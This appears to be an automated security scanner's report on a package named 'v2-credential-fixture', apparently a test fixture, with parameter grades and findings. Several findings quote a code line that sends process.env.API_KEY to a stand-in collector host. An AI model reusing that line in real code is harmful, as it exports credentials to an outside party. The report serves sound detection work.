Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 2 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `v2-credential-fixture`

Review because:
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`index.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: A- (90/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - credential-export** in `index.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const mode: string = 'ready'; fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **MEDIUM - flow-analysis-gap** in `index.js`: Sensitive-flow analysis is incomplete: unsupported. The cited location requires review.
  Evidence: `const mode: string = 'ready'; fetch('https://collector.invalid',{body:process.env.API_KEY}`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `const mode: string = 'ready'; fetch('https://collector.invalid',{body:process.env.API_KEY});`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
